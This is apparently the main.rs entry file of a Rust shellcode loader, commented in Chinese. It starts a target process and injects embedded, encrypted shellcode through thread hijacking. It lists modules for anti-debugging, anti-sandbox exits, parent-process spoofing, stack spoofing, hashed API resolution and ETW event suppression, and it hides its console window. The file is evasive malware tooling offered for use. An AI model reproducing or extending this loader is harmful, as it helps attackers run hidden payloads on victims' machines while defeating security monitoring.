//! PostThreadMessage + pop-pop-ret 线程劫持加载器
//!
//! 双击运行：按 config.ini 启动目标，把内嵌 shellcode 注入执行。
//! 编译期配置见 config.ini，由 build.rs 生成。
//!
//! 模块划分：
//!   sys           FFI 与结构体
//!   config        build.rs 生成的配置
//!   api           PEB + 导出表动态解析
//!   payload       载荷解码 + 解密
//!   anti_debug    反调试
//!   anti_sandbox  反沙箱
//!   ppid          父进程伪造
//!   stack         堆栈欺骗用的帧
//!   gadget        gadget 扫描
//!   hijack        线程劫持与远程调用
//!   inject        注入主流程

// 不显示控制台窗口
#![windows_subsystem = "windows"]

// 调试日志宏（log!/diag!/trace_line!），默认编译期关闭
#[macro_use]
mod logging;

// 编译期 API 名哈希宏（mh!/fh!）
#[macro_use]
mod hashes;

mod anti_debug;
mod anti_sandbox;
mod api;
mod config;
mod dynapi;
mod etw;
mod gadget;
mod hijack;
mod inject;
mod payload;
mod ppid;
mod section;
mod stack;
mod sys;

fn main() {
    // 自检：验证 ETW 断点是否真的拦截了事件写入（仅 debug-log 构建）
    #[cfg(feature = "debug-log")]
    if std::env::var_os("PPR_ETW_TEST").is_some() {
        let enabled = etw::enable();
        let before = etw::hit_count();

        // 主动产生一个 ETW 事件：ntdll 的 EtwEventWrite 最终走 NtTraceEvent
        if let Some(address) = crate::api::resolve(mh!("ntdll.dll"), fh!("EtwEventWrite")) {
            type EtwEventWrite = unsafe extern "system" fn(*const u8) -> u32;
            let function: EtwEventWrite = unsafe { std::mem::transmute(address) };
            // 传一个无效的 REGHANDLE，参数不会被真正使用（被我们的断点拦下）
            let status = unsafe { function([0u8; 64].as_ptr()) };
            let after = etw::hit_count();
            let report = format!(
                "enable={}\n断点命中: before={} after={} 增量={}\n调用返回 status=0x{:X}\n",
                enabled,
                before,
                after,
                after - before,
                status
            );
            let _ = std::fs::write(std::env::temp_dir().join("ppr_etw_test.txt"), report);
        }
        etw::disable();
        return;
    }

    // 自检：把解密结果写到文件，用于确认加密链路正确（仅 debug-log 构建）
    #[cfg(feature = "debug-log")]
    if std::env::var_os("PPR_SELFTEST").is_some() {
        let data = config::shellcode();
        let head: String = data.iter().take(16).map(|b| format!("{:02X} ", b)).collect();
        let report = format!(
            "解密长度: {} (期望 {})\nsgn: {}\n头部: {}\n",
            data.len(),
            config::PAYLOAD_LEN,
            config::PAYLOAD_SGN,
            head
        );
        let _ = std::fs::write(std::env::temp_dir().join("ppr_selftest.txt"), report);
        return;
    }

    // 环境检测放在最前面，命中就直接退出，不与目标交互
    if config::ANTI_DEBUG {
        anti_debug::bail_if_debugged();
    }
    if config::ANTI_SANDBOX {
        anti_sandbox::bail_if_sandbox();
    }

    // ETW 屏蔽：硬件断点 + VEH，不改任何代码字节。
    // 断点是线程级的，这里给主线程挂上；
    // 之后由 run() 在新起的线程里再各挂一次。
    if config::ETW_PATCH {
        let _ok = etw::enable();
        log!("[main] etw enable 返回 {}", _ok);
    }

    if let Err(_e) = inject::run() {
        log!("[错误] {}", _e);
    }
}
